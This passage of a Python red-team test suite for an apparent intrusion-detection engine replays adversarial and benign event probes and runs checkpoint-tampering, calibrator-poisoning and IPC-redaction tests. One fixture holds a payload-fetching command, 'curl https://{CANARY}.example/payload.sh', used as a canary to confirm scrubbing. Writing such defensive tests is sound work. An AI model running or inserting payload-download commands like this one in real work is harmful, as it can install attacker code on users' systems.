            ev(0, "kernel", "credential", 6.5, pid=9171, cause_key=810701, session_key=0xA107),
            ev(86760, "network", "exfil_c2", 6.5, pid=9172, cause_key=810702, session_key=0xA107),
        ],
    })

    # RT2_08: Benign 16-child cargo/pytest/clang/npm swarm storm
    ev8 = []
    for i in range(16):
        pl = ("kernel", "static")[i % 2]
        tac = ("execution", "recon")[i % 2]
        ev8.append(ev(i * 0.2, pl, tac, 3.8, pid=9180 + i, cause_key=810800 + i, benign_role="build", session_key=0xB108))
    probes.append({
        "id": "RT2_08_TWIN_BUILD_16CHILD_SWARM",
        "kind": "benign",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "expect": "max_level <= 2 (0% FP on 16-child build swarm)",
        "events": ev8,
    })

    # --- Category 2: OP-eFuse v2 ---
    probes.append({
        "id": "RT2_09_EFUSE_REVERSE_KILLCHAIN",
        "kind": "adv",
        "surface": "OP-eFuse v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "reverse ExfilC2->Credential gets lower log_e than forward (BETA_REV=0.08)",
        "events": [
            ev(0, "kernel", "exfil_c2", 3.2, pid=9209, cause_key=820901),
            ev(10, "kernel", "credential", 3.2, pid=9209, cause_key=820902),
        ],
    })
    probes.append({
        "id": "RT2_10_EFUSE_FORWARD_KILLCHAIN",
        "kind": "benign",
        "surface": "OP-eFuse v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "forward Credential->ExfilC2 gets strictly higher log_e than reverse (BETA_FWD=0.30)",
        "events": [
            ev(0, "kernel", "credential", 3.2, pid=9210, cause_key=821001),
            ev(10, "kernel", "exfil_c2", 3.2, pid=9210, cause_key=821002),
        ],
    })
    probes.append({
        "id": "RT2_11_EFUSE_3STEP_NONMONOTONE_BET",
        "kind": "adv",
        "surface": "OP-eFuse v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "Rust==Python exact log_e on Recon(2.0)->Impact(5.0)->Credential(2.0) (catches missing max(ev))",
        "events": [
            ev(0, "kernel", "recon", 2.0, pid=9211, cause_key=821101),
            ev(10, "kernel", "impact", 5.0, pid=9211, cause_key=821102),
            ev(20, "kernel", "credential", 2.0, pid=9211, cause_key=821103),
        ],
    })
    probes.append({
        "id": "RT2_12_EFUSE_ABA_TACTIC_OSCILLATION",
        "kind": "adv",
        "surface": "OP-eFuse v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "Rust==Python exact log_e on A->B->A tactic oscillation",
        "events": [
            ev(0, "kernel", "credential", 3.0, pid=9212, cause_key=821201),
            ev(10, "kernel", "exfil_c2", 3.0, pid=9212, cause_key=821202),
            ev(20, "kernel", "credential", 3.0, pid=9212, cause_key=821203),
        ],
    })
    probes.append({
        "id": "RT2_13_EFUSE_NAN_INF_HUGE_E",
        "kind": "adv",
        "surface": "OP-eFuse v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "NaN/Inf/-Inf/-50/1e308 sanitize cleanly, zero non-finite outputs, no R3 from NaN/Inf",
        "events": [
            ev(0, "kernel", "credential", "NaN", pid=9213, cause_key=821301),
            ev(1, "network", "exfil_c2", "Inf", pid=9213, cause_key=821302),
            ev(2, "static", "execution", "-Inf", pid=9213, cause_key=821303),
            ev(3, "memory", "defense_evasion", -50.0, pid=9213, cause_key=821304),
            ev(4, "deception", "impact", 1e308, pid=9213, cause_key=821305),
        ],
    })
    tacs_8 = ["recon", "initial_access", "execution", "persistence", "priv_esc", "defense_evasion", "credential", "exfil_c2"]
    probes.append({
        "id": "RT2_14_EFUSE_SINGLE_PLANE_SATURATION",
        "kind": "adv",
        "surface": "OP-eFuse v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "8 distinct tactics with e=50.0 on Network alone must stay <= R2",
        "events": [
            ev(i, "network", t, 50.0, pid=9214, cause_key=821400 + i)
            for i, t in enumerate(tacs_8)
        ],
    })
    probes.append({
        "id": "RT2_17_EFUSE_2PLANE_SWARM_PARITY",
        "kind": "benign",
        "surface": "SessionCluster",
        "mode": "adaptive",
        "power": "battery",
        "expect": "2-PID 2-plane (e=4.0, e=4.0) cluster exact Python==Rust parity",
        "events": [
            ev(0, "kernel", "credential", 4.0, pid=9217, cause_key=821701, session_key=0xA217),
            ev(2, "network", "exfil_c2", 4.0, pid=9218, cause_key=821702, session_key=0xA217),
        ],
    })

    # --- Category 3: EVSI-Cue v2 & DeepProbe ---
    probes.append({
        "id": "RT2_18_EVSI_BAT_GREY_LOW",
        "kind": "benign",
        "surface": "EVSI-Cue v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "Battery grey-zone (e=1.8, u=0.65, du=0.70) exact Python==Rust cue parity",
        "events": [
            ev(0, "static", "execution", 1.8, pid=9318, artifact_ino=9318, cause_key=831801, epistemic_u=0.65, delta_u_exp=0.70),
        ],
    })
    probes.append({
        "id": "RT2_19_EVSI_BAT_GREY_HIGH",
        "kind": "benign",
        "surface": "EVSI-Cue v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "Battery grey-zone (e=4.9, u=0.60, du=0.65) exact Python==Rust cue parity",
        "events": [
            ev(0, "static", "execution", 4.9, pid=9319, artifact_ino=9319, cause_key=831901, epistemic_u=0.60, delta_u_exp=0.65),
        ],
    })
    probes.append({
        "id": "RT2_20_TWIN_AC_LOW_U_100FILE_STORM",
        "kind": "benign",
        "surface": "EVSI-Cue v2",
        "mode": "adaptive",
        "power": "ac",
        "expect": "0 cue.deep_probe across 100 low-u static files on AC",
        "events": [
            ev(i * 0.5, "static", "execution", 1.2 + (i % 4) * 0.1, pid=9320 + i, artifact_ino=932000 + i, cause_key=832000 + i, epistemic_u=0.05 + (i % 6) * 0.01, delta_u_exp=0.05 + (i % 6) * 0.01)
            for i in range(100)
        ],
    })
    probes.append({
        "id": "RT2_21_EVSI_ALREADY_R3_REDUNDANT_CUE",
        "kind": "adv",
        "surface": "EVSI-Cue v2",
        "mode": "adaptive",
        "power": "battery",
        "expect": "already-decided R3+ entity on Battery should suppress redundant deep_probe/mem_inspect cues",
        "events": [
            ev(0, "memory", "defense_evasion", 6.0, pid=9321, cause_key=832101),
            ev(1, "network", "exfil_c2", 6.0, pid=9321, cause_key=832102),
            ev(2, "static", "execution", 4.8, pid=9321, artifact_ino=9321, cause_key=832103, epistemic_u=0.5, delta_u_exp=0.5),
        ],
    })
    probes.append({
        "id": "RT2_22_EVSI_STATIC_HIGH_E_CERTAIN_INO",
        "kind": "adv",
        "surface": "EVSI-Cue v2",
        "mode": "adaptive",
        "power": "ac",
        "expect": "certain static artifact (e=5.4, u=0.0, du=0.0) should emit 0 deep_probe",
        "events": [
            ev(0, "static", "execution", 5.4, pid=9322, artifact_ino=9322, cause_key=832201, epistemic_u=0.0, delta_u_exp=0.0),
        ],
    })

    # --- Category 4: Confused-Deputy vs Benign Twins ---
    probes.append({
        "id": "RT2_26_DEPUTY_IDE_OOE_LOW_E",
        "kind": "adv",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "out_of_envelope=True even at e=1.0 must escalate >= R2 (no fast-path bypass!)",
        "events": [
            ev(0, "kernel", "credential", 1.0, pid=9426, benign_role="ide", out_of_envelope=True, cause_key=842601),
        ],
    })
    probes.append({
        "id": "RT2_27_DEPUTY_IDE_CRED_TURNTAKING",
        "kind": "adv",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "Ide agentic egress + Kernel Credential read -> revoke discount, >= R2",
        "events": [
            ev(0, "network", "exfil_c2", 4.0, pid=9427, benign_role="ide", cause_key=842701),
            ev(2, "kernel", "credential", 3.6, pid=9427, benign_role="ide", cause_key=842702),
        ],
    })
    probes.append({
        "id": "RT2_28_DEPUTY_BUILD_OOE_EXFIL",
        "kind": "adv",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "Build out_of_envelope=True e=3.5 -> >= R2 + scrutiny/mem cues",
        "events": [
            ev(0, "kernel", "credential", 3.5, pid=9428, benign_role="build", out_of_envelope=True, cause_key=842801),
        ],
    })
    probes.append({
        "id": "RT2_29_DEPUTY_BROWSER_IOURING",
        "kind": "adv",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "Browser with TAINT_IO_URING e=2.5 -> >= R2",
        "events": [
            ev(0, "kernel", "execution", 2.5, pid=9429, benign_role="browser", taint_flags=TAINT_IO_URING, cause_key=842901),
        ],
    })
    probes.append({
        "id": "RT2_30_DEPUTY_CONTAINER_IOURING_LOW_E",
        "kind": "adv",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "Container with TAINT_IO_URING e=1.5 -> >= R2 (note: potential modern io_uring FP risk)",
        "events": [
            ev(0, "kernel", "execution", 1.5, pid=9430, benign_role="container", taint_flags=TAINT_IO_URING, cause_key=843001),
        ],
    })
    probes.append({
        "id": "RT2_31_DEPUTY_SPOOFED_ESYS_INLINE",
        "kind": "adv",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "use_untrusted": True,
        "expect": "untrusted inline benign_role=esys on pid=9431 must be stripped -> >= R3 on 2-plane hit",
        "events": [
            ev(0, "kernel", "credential", 5.2, pid=9431, benign_role="esys", cause_key=843101),
            ev(1, "network", "exfil_c2", 5.2, pid=9431, benign_role="esys", cause_key=843102),
        ],
    })
    probes.append({
        "id": "RT2_32_TWIN_IDE_WORKSPACE",
        "kind": "benign",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "max_level <= 2",
        "events": [
            ev(0, "kernel", "execution", 2.8, pid=9432, benign_role="ide", cause_key=843201),
            ev(2, "network", "exfil_c2", 2.4, pid=9432, benign_role="ide", cause_key=843202),
        ],
    })
    probes.append({
        "id": "RT2_33_TWIN_BUILD_CARGO_TEST",
        "kind": "benign",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "max_level <= 2",
        "events": [
            ev(0, "static", "execution", 3.0, pid=9433, benign_role="build", cause_key=843301),
            ev(1, "kernel", "execution", 2.6, pid=9433, benign_role="build", cause_key=843302),
        ],
    })
    probes.append({
        "id": "RT2_34_TWIN_BROWSER_WASM_JIT",
        "kind": "benign",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "max_level <= 2 (Browser JIT exemption)",
        "events": [
            ev(0, "memory", "defense_evasion", 4.5, pid=9434, benign_role="browser", cause_key=843401),
        ],
    })
    probes.append({
        "id": "RT2_35_TWIN_GIT_SSH_AND_PWDMGR",
        "kind": "benign",
        "surface": "Confused-Deputy",
        "mode": "adaptive",
        "power": "battery",
        "expect": "max_level <= 2 (git SSH + keepassxc sync without exfil turn-taking)",
        "events": [
            ev(0, "kernel", "credential", 2.4, pid=9435, benign_role="build", cause_key=843501),
            ev(1, "network", "exfil_c2", 2.2, pid=9436, benign_role="pwdmgr", cause_key=843502),
        ],
    })

    # --- Category 5 (replay portion): Anti-Echo ---
    probes.append({
        "id": "RT2_36_ANTI_ECHO_CUES_REJECT",
        "kind": "adv",
        "surface": "Anti-Echo",
        "mode": "adaptive",
        "power": "battery",
        "expect": "independent_physical=False -> R0, mesh.echo_rejected, 0 cues",
        "events": [
            ev(0, "memory", "defense_evasion", 15.0, pid=9536, independent_physical=False, cause_key=853601),
            ev(1, "static", "execution", 15.0, pid=9536, independent_physical=False, cause_key=853602),
        ],
    })

    # --- Category 7: Shadow, Off, E_sys ---
    probes.append({
        "id": "RT2_41_SHADOW_MODE_HARD_CAP",
        "kind": "adv",
        "surface": "Shadow/Off/E_sys",
        "mode": "shadow",
        "power": "battery",
        "expect": "Shadow mode MUST stay <= R2 even under hard_integrity + hard_canary + swarm + confused_deputy",
        "events": [
            ev(0, "integrity", "priv_esc", 15.0, pid=9641, hard_invariant=True, cause_key=864101, session_key=0xA641),
            ev(1, "deception", "impact", 15.0, pid=9642, hard_invariant=True, verified_trap=True, cause_key=864102, session_key=0xA641),
            ev(2, "kernel", "credential", 4.0, pid=9643, benign_role="ide", out_of_envelope=True, cause_key=864103),
        ],
    })
    probes.append({
        "id": "RT2_42_OFF_MODE_QUIESCENCE",
        "kind": "benign",
        "surface": "Shadow/Off/E_sys",
        "mode": "off",
        "power": "battery",
        "expect": "Off mode returns R0 and 0 cues",
        "events": [
            ev(0, "integrity", "priv_esc", 15.0, pid=9644, hard_invariant=True, cause_key=864201),
            ev(1, "deception", "impact", 15.0, pid=9644, hard_invariant=True, verified_trap=True, cause_key=864202),
        ],
    })
    probes.append({
        "id": "RT2_43_ESYS_PID1_AND_GNOME_SHELL",
        "kind": "benign",
        "surface": "Shadow/Off/E_sys",
        "mode": "adaptive",
        "power": "battery",
        "exec_roles": [{"pid": 1050, "start_ns": 1050, "path": "/usr/bin/gnome-shell"}],
        "expect": "E_sys (pid=1 and gnome-shell) stays <= R2 even on multi-plane hits + cluster",
        "events": [
            ev(0, "kernel", "credential", 6.0, pid=1, cause_key=864301, session_key=0xA643),
            ev(1, "network", "exfil_c2", 6.0, pid=1, cause_key=864302, session_key=0xA643),
            ev(2, "kernel", "credential", 6.0, pid=1050, cause_key=864303, session_key=0xA643),
            ev(3, "network", "exfil_c2", 6.0, pid=1050, cause_key=864304, session_key=0xA643),
        ],
    })

    for p in probes:
        p["digest_sha256"] = _digest_probe(p)
    return probes


def run_python_replay(spec: dict[str, Any]) -> dict[str, Any]:
    eng = HearthMeshEngine(mode=spec["mode"], power=spec["power"])
    if "telemetry" in spec:
        t = spec["telemetry"]
        eng.set_power_telemetry(PowerTelemetry(
            on_ac=bool(t.get("on_ac", spec["power"] == "ac")),
            soc_frac=_parse_f(t.get("soc_frac", 0.80), 0.80),
            cpu_temp_c=_parse_f(t.get("cpu_temp_c", 45.0), 45.0),
            nvme_temp_c=_parse_f(t.get("nvme_temp_c", 38.0), 38.0),
            c0_piggyback=bool(t.get("c0_piggyback", False)),
        ))
    for r in spec.get("exec_roles", ()):
        eng.register_exec_role(int(r["pid"]), int(r["start_ns"]), str(r["path"]))
    untrusted = bool(spec.get("use_untrusted", False))
    max_level = 0
    last_level = 0
    last_rule = "mesh.none"
    last_log_e = 0.0
    max_log_e = 0.0
    all_cues: list[str] = []
    last_cues: list[str] = []
    non_finite = False
    last_skipped = False
    for e in spec["events"]:
        if untrusted:
            v = eng.ingest_raw({
                **e,
                "e_value": _parse_f(e["e_value"], 1.0),
                "epistemic_u": _parse_f(e["epistemic_u"], -1.0),
                "delta_u_exp": _parse_f(e["delta_u_exp"], -1.0),
                "dissonance": _parse_f(e["dissonance"], 0.0),
            })
        else:
            obs = MeshObservation(
                ts_ns=int(e["ts_ns"]),
                plane=str(e["plane"]),
                tactic=str(e["tactic"]),
                e_value=_parse_f(e["e_value"], 1.0),
                pid=int(e["pid"]),
                start_ns=int(e["start_ns"]),
                lineage_id=int(e["lineage_id"]),
                artifact_ino=int(e["artifact_ino"]),
                peer_hash=int(e["peer_hash"]),
                cause_key=int(e["cause_key"]),
                edge_kind=str(e["edge_kind"]),
                target_lineage=int(e["target_lineage"]),
                benign_role=str(e["benign_role"]),
                hard_invariant=bool(e["hard_invariant"]),
                verified_trap=bool(e["verified_trap"]),
                cue_nonce=int(e["cue_nonce"]),
                independent_physical=bool(e["independent_physical"]),
                telemetry_loss=bool(e["telemetry_loss"]),
                epistemic_u=_parse_f(e["epistemic_u"], -1.0),
                delta_u_exp=_parse_f(e["delta_u_exp"], -1.0),
                dissonance=_parse_f(e["dissonance"], 0.0),
                session_key=int(e["session_key"]),
                taint_flags=int(e["taint_flags"]),
                out_of_envelope=bool(e["out_of_envelope"]),
            )
            v = eng.ingest(obs)
        if not math.isfinite(v.log_e_total):
            non_finite = True
        max_level = max(max_level, v.response_level)
        max_log_e = max(max_log_e, v.log_e_total)
        last_level = v.response_level
        last_rule = v.rule_id
        last_log_e = v.log_e_total
        last_skipped = v.skipped_fastpath
        last_cues = sorted(c.cue_kind for c in v.cues)
        all_cues.extend(c.cue_kind for c in v.cues)
    all_cues.sort()
    return {
        "max_level": max_level,
        "last_level": last_level,
        "last_rule": last_rule,
        "last_log_e": round(last_log_e, 4),
        "max_log_e": round(max_log_e, 4),
        "all_cues": all_cues,
        "last_cues": last_cues,
        "non_finite": non_finite,
        "last_skipped": last_skipped,
        "learning_frozen": eng.learning_frozen,
    }


def run_python_specials() -> dict[str, Any]:
    out: dict[str, Any] = {}

    # RT2_15: Calibrator poison clamp
    eng = HearthMeshEngine(mode="adaptive", power="battery")
    for i in range(10_000):
        eng.record_benign_feedback(3, BASE_TS + i)
    min_m = eng.rule_multiplier(3)
    for i in range(10_000):
        eng.record_confirmed_tp(3, BASE_TS + 20_000 + i)
    max_m = eng.rule_multiplier(3)
    out["RT2_15_CALIBRATOR_POISON_CLAMP"] = {
        "min_mult": round(min_m, 6),
        "max_mult": round(max_m, 6),
        "pass": (0.85 <= min_m <= 0.851) and (1.149 <= max_m <= 1.15),
    }

    # RT2_16: Calibrator frozen no-op + R5
    eng = HearthMeshEngine(mode="adaptive", power="battery")
    before = eng.rule_multiplier(7)
    eng.ingest(MeshObservation(ts_ns=BASE_TS, plane="kernel", tactic="execution", e_value=1.0, telemetry_loss=True))
    frozen_loss = eng.learning_frozen
    for i in range(50):
        eng.record_benign_feedback(7, BASE_TS + i + 1)
        eng.record_confirmed_tp(7, BASE_TS + i + 100)
    during = eng.rule_multiplier(7)
    eng.resume_learning()
    resumed_loss = not eng.learning_frozen
    eng.ingest(MeshObservation(
        ts_ns=BASE_TS + 200 * SECOND, plane="integrity", tactic="priv_esc", e_value=15.0,
        pid=9901, start_ns=9901, lineage_id=9901, hard_invariant=True,
    ))
    eng.resume_learning()
    stuck_r5 = eng.learning_frozen
    out["RT2_16_CALIBRATOR_FROZEN_NOOP"] = {
        "before": before,
        "during_loss": during,
        "frozen_after_loss": frozen_loss,
        "resumed_after_loss": resumed_loss,
        "stuck_frozen_after_r5": stuck_r5,
        "pass": before == during and frozen_loss and resumed_loss and stuck_r5,
    }

    # RT2_23: Bogus temp 65261.85 (both direct shadow_price_lambda AND engine.set_power_telemetry)
    tel_b = PowerTelemetry(on_ac=False, soc_frac=0.80, cpu_temp_c=65261.85, nvme_temp_c=38.0)
    lam_direct = shadow_price_lambda(tel_b, power="battery", strict_mode=False)
    eng_t = HearthMeshEngine(mode="adaptive", power="battery")
    eng_t.set_power_telemetry(tel_b)
    lam_via_engine = shadow_price_lambda(eng_t.power_telemetry(), power="battery", strict_mode=False)
    lam_norm = shadow_price_lambda(PowerTelemetry(on_ac=False, soc_frac=0.80), power="battery", strict_mode=False)
    out["RT2_23_EVSI_BOGUS_TEMP_65261"] = {
        "lambda_direct": round(lam_direct, 4),
        "lambda_via_engine": round(lam_via_engine, 4),
        "lambda_normal": round(lam_norm, 4),
        "engine_clamped_to_hot": lam_via_engine > lam_norm + 0.5,
    }

    # RT2_24: Bogus soc / NaN / Inf / negative
    t1 = PowerTelemetry(on_ac=False, soc_frac=-5.0, cpu_temp_c=float("nan"), nvme_temp_c=float("inf"))
    t2 = PowerTelemetry(on_ac=False, soc_frac=99.0, cpu_temp_c=-10.0, nvme_temp_c=250.0)
    l1 = shadow_price_lambda(t1, power="battery")
    l2 = shadow_price_lambda(t2, power="battery")
    v_nan = compute_evsi_cue(
        CUE_DEEP_PROBE, float("nan"), float("inf"),
        epistemic_u=float("nan"), delta_u_exp=float("inf"), dissonance=-3.0,
        tactic="execution", plane="static", power="battery", telemetry=t1,
    )
    out["RT2_24_EVSI_BOGUS_SOC_NEG_AND_99"] = {
        "lam_neg_soc": round(l1, 4),
        "lam_huge_soc": round(l2, 4),
        "evsi_nan_input": round(v_nan, 4),
        "all_finite": math.isfinite(l1) and math.isfinite(l2) and math.isfinite(v_nan),
    }

    # RT2_25: cue_mi_factor & novelty drift
    t_bat = PowerTelemetry(on_ac=False, soc_frac=0.80)
    e_imm_de = compute_evsi_cue(CUE_IMMUNE_PRE_SHADOW, 2.0, 4.0, epistemic_u=0.5, delta_u_exp=0.5, tactic="defense_evasion", plane="kernel", telemetry=t_bat)
    e_mem_imm = compute_evsi_cue(CUE_MEM_INSPECT, 2.0, 4.0, epistemic_u=0.5, delta_u_exp=0.5, tactic="execution", plane="immune", telemetry=t_bat)
    e_dp_net = compute_evsi_cue(CUE_DEEP_PROBE, 2.0, 4.0, epistemic_u=0.6, delta_u_exp=0.6, tactic="execution", plane="network", telemetry=t_bat)
    e_dp_act = compute_evsi_cue(CUE_DEEP_PROBE, 2.0, 4.0, epistemic_u=0.6, delta_u_exp=0.6, tactic="execution", plane="static", active_planes=("static",), telemetry=t_bat)
    out["RT2_25_EVSI_MI_FACTOR_DRIFT"] = {
        "immune_pre_shadow_defense_evasion": round(e_imm_de, 4),
        "mem_inspect_from_immune": round(e_mem_imm, 4),
        "deep_probe_from_network": round(e_dp_net, 4),
        "deep_probe_static_active": round(e_dp_act, 4),
        "mi_imm_de": cue_mi_factor(CUE_IMMUNE_PRE_SHADOW, "defense_evasion", "kernel"),
        "mi_mem_imm": cue_mi_factor(CUE_MEM_INSPECT, "execution", "immune"),
        "mi_dp_net": cue_mi_factor(CUE_DEEP_PROBE, "execution", "network"),
    }

    # RT2_36 extra: observation_from_alert anti-echo
    echo_rules = [
        "cue.mem_inspect", "cue.deep_probe", "cue.probe_scan",
        "cue.immune_pre_shadow", "cue.deception_arm_lure",
        "Cue.deep_probe", " wall.mesh_egress_hold", "wall.mesh_egress_scrutiny",
        "wall.mesh_watch_ioc", "mesh.r3_cluster_swarm",
    ]
    echo_results = {r: (observation_from_alert(r, "test (PID 9999)", pid=9999, ts_ns=BASE_TS) is None) for r in echo_rules}
    out["RT2_36_ALERT_ANTI_ECHO"] = {
        "all_none": all(echo_results.values()),
        "details": echo_results,
    }

    # RT2_37: Forged cue_nonce suppression
    eng = HearthMeshEngine(mode="adaptive", power="battery")
    v1 = eng.ingest(MeshObservation(
        ts_ns=BASE_TS, plane="static", tactic="execution", e_value=3.4,
        pid=9370, start_ns=9370, lineage_id=9370, cause_key=937001,
        epistemic_u=0.7, delta_u_exp=0.7,
    ))
    real_nonce = v1.cues[0].cue_nonce if v1.cues else 0
    v_forged = eng.ingest(MeshObservation(
        ts_ns=BASE_TS + 20 * SECOND, plane="kernel", tactic="execution", e_value=3.6,
        pid=9371, start_ns=9371, lineage_id=9371, cause_key=937002,
        cue_nonce=987654, epistemic_u=0.7, delta_u_exp=0.7,
    ))
    v_real = eng.ingest(MeshObservation(
        ts_ns=BASE_TS + 40 * SECOND, plane="kernel", tactic="execution", e_value=3.6,
        pid=9372, start_ns=9372, lineage_id=9372, cause_key=937003,
        cue_nonce=real_nonce, epistemic_u=0.7, delta_u_exp=0.7,
    ))
    out["RT2_37_FORGED_CUE_NONCE_SUPPRESS"] = {
        "real_nonce": real_nonce,
        "forged_emitted_cues": len(v_forged.cues),
        "real_nonce_emitted_cues": len(v_real.cues),
        "pass": len(v_forged.cues) > 0 and len(v_real.cues) == 0,
    }

    # RT2_38: core_alerts.validate_unified
    now = 50_000_000_000
    epoch = 10_000_000_000
    def _mk(rows: list[list[Any]]) -> list[Any]:
        return [epoch, "lsm", "balanced", False, False, True, rows]
    ca: dict[str, bool] = {}
    for name, pkt, should_pass in [
        ("accept_deep_probe", _mk([[1, "cue.deep_probe", 1234, 20_000_000_000]]), True),
        ("accept_cluster_swarm", _mk([[1, "mesh.r3_cluster_swarm", 1234, 20_000_000_000]]), True),
        ("reject_forged_rule", _mk([[1, "mesh.forged_evil", 1234, 20_000_000_000]]), False),
        ("reject_ts_before_epoch", _mk([[1, "cue.deep_probe", 1234, 5_000_000_000]]), False),
        ("reject_ts_future", _mk([[1, "cue.deep_probe", 1234, now + 1]]), False),
        ("reject_ts_backwards", _mk([[1, "cue.deep_probe", 1234, 30_000_000_000], [2, "mesh.r3_cluster_swarm", 1234, 25_000_000_000]]), False),
        ("reject_dup_seq", _mk([[1, "cue.deep_probe", 1234, 20_000_000_000], [1, "mesh.r3_cluster_swarm", 1234, 21_000_000_000]]), False),
        ("reject_pid_overflow", _mk([[1, "cue.deep_probe", 1 << 31, 20_000_000_000]]), False),
    ]:
        ok = False
        try:
            core_alerts.validate_unified(pkt, now)
            ok = True
        except ValueError:
            ok = False
        ca[name] = (ok == should_pass)
    out["RT2_38_CORE_ALERTS_VALIDATE_UNIFIED"] = {"pass": all(ca.values()), "checks": ca}

    # RT2_39: emit_hearthshell_intent PII canary check via real AF_UNIX SOCK_SEQPACKET
    with tempfile.TemporaryDirectory(prefix="hm2-rt-ipc-") as td:
        sock_path = Path(td) / "wall-cues"
        received: list[bytes] = []
        srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET)
        srv.bind(str(sock_path))
        srv.listen(4)
        srv.settimeout(2.0)
        done = threading.Event()
        def _srv() -> None:
            try:
                while not done.is_set():
                    try:
                        conn, _ = srv.accept()
                    except socket.timeout:
                        break
                    with conn:
                        data = conn.recv(1024)
                        received.append(data)
                        conn.send(b"ok")
            finally:
                srv.close()
        th = threading.Thread(target=_srv, daemon=True)
        th.start()
        report = {
            "tier_num": 3,
            "raw_clipboard": f"curl https://{CANARY}.example/payload.sh",
            "extracted_iocs": {
                "domains": [f"{CANARY}.example"],
                "urls": [f"https://{CANARY}.example/a?tok={CANARY}"],
            },
        }
        sent = emit_hearthshell_intent(report, ts_ns=BASE_TS, sock_path=sock_path, verify_owner=False)
        done.set()
        th.join(timeout=2.0)
        joined = b"".join(received)
        canary_found = CANARY.encode("ascii") in joined
        out["RT2_39_IPC_EMIT_HEARTHSHELL_CANARY"] = {
            "sent": sent,
            "frames_received": len(received),
            "canary_absent": not canary_found,
            "pass": sent and len(received) >= 1 and not canary_found,
        }

    # RT2_40: Python HMAC-SHA256 checkpoint tamper suite + symlink/hardlink + unlatched cluster cap
    eng = HearthMeshEngine(mode="adaptive", power="battery")
    eng.register_exec_role(1050, 1050, "/usr/bin/gnome-shell")
    eng.ingest(MeshObservation(
        ts_ns=BASE_TS, plane="kernel", tactic="credential", e_value=4.5,
        pid=1050, start_ns=1050, lineage_id=1050, cause_key=4001,
    ))
    eng.ingest(MeshObservation(
        ts_ns=BASE_TS + SECOND, plane="network", tactic="exfil_c2", e_value=4.5,
        pid=9400, start_ns=9400, lineage_id=9400, session_key=0x4040, cause_key=4002,
    ))
    key = b"hm2-redteam-mock-key-32-bytes-ok"
    blob = eng.export_checkpoint(key, boot_offset_ns=100, now_boottime_ns=BASE_TS + 2 * SECOND)
    flip_hdr = bytearray(blob); flip_hdr[12] ^= 1
    bad_ver = bytearray(blob); bad_ver[8:12] = struct.pack("<I", 1)
    bad_magic = bytearray(blob); bad_magic[0:8] = b"HMESHV1\0"
    trunc = blob[:-1]
    trailing = blob + b"\x00"
    oversized = b"\x00" * 32_769
    short_rejected = False
    try:
        eng.export_checkpoint(b"x", now_boottime_ns=BASE_TS)
    except ValueError:
        short_rejected = True

    nan_blob = encode_checkpoint_envelope(b'{"entities":[[1,0,false,false,false,[[1,NaN,0,"kernel","execution"]]]]}', key, now_boottime_ns=BASE_TS)
    bad_plane_blob = encode_checkpoint_envelope(b'{"entities":[[1,0,false,false,false,[[1,2.0,0,"bogus_plane","execution"]]]]}', key, now_boottime_ns=BASE_TS)
    neg_inode_blob = encode_checkpoint_envelope(b'{"inodes":[[10,0,1,2,-999.0,"static","execution"]]}', key, now_boottime_ns=BASE_TS)
    bool_age_blob = encode_checkpoint_envelope(b'{"entities":[[1,true,false,false,false,[]]]}', key, now_boottime_ns=BASE_TS)
    unlatched_cl_payload = json.dumps({
        "clusters": [[1000 + i, 0, False, []] for i in range(10)]
    }, separators=(",", ":")).encode("utf-8")
    unlatched_cl_blob = encode_checkpoint_envelope(unlatched_cl_payload, key, now_boottime_ns=BASE_TS)
    eng_cl = HearthMeshEngine(mode="adaptive", power="battery")
    for i in range(64):
        eng_cl._clusters_hot[2000 + i] = eng_cl._clusters_hot.get(2000 + i)  # placeholder filled below
    eng_cl._clusters_hot.clear()
    for i in range(64):
        from hearth_mesh import _SessionCluster
        eng_cl._clusters_hot[2000 + i] = _SessionCluster(session_key=2000 + i, last_seen_ns=BASE_TS, latched=True)
    eng_cl.import_checkpoint(unlatched_cl_blob, key, now_boottime_ns=BASE_TS)
    hot_overflow_count = len(eng_cl._clusters_hot)

    with tempfile.TemporaryDirectory(prefix="hm2-rt-ckpt-") as td:
        real_f = Path(td) / "real.ckpt"
        real_f.write_bytes(blob)
        os.chmod(real_f, 0o600)
        sym_f = Path(td) / "sym.ckpt"
        sym_f.symlink_to(real_f)
        hard_f = Path(td) / "hard.ckpt"
        os.link(real_f, hard_f)
        sym_rejected = safe_read_checkpoint(sym_f) is None
        hard_rejected = safe_read_checkpoint(hard_f) is None

    imp = HearthMeshEngine(mode="adaptive", power="battery")
    valid_ok = imp.import_checkpoint(blob, key, now_boottime_ns=BASE_TS + 5 * SECOND)
    v_esys_post = imp.ingest(MeshObservation(
        ts_ns=BASE_TS + 6 * SECOND, plane="network", tactic="exfil_c2", e_value=5.5,
        pid=1050, start_ns=1050, lineage_id=1050, cause_key=4003,
    ))

    out["RT2_40_CHECKPOINT_TAMPER_SUITE"] = {
        "blob_len": len(blob),
        "valid_import_ok": valid_ok,
        "flip_hdr_rejected": verify_and_decode_checkpoint(bytes(flip_hdr), key) is None,
        "bad_ver_rejected": verify_and_decode_checkpoint(bytes(bad_ver), key) is None,
        "bad_magic_rejected": verify_and_decode_checkpoint(bytes(bad_magic), key) is None,
        "trunc_rejected": verify_and_decode_checkpoint(trunc, key) is None,
        "trailing_rejected": verify_and_decode_checkpoint(trailing, key) is None,
        "wrong_key_rejected": verify_and_decode_checkpoint(blob, b"wrong-key-32-bytes-0000000000000") is None,
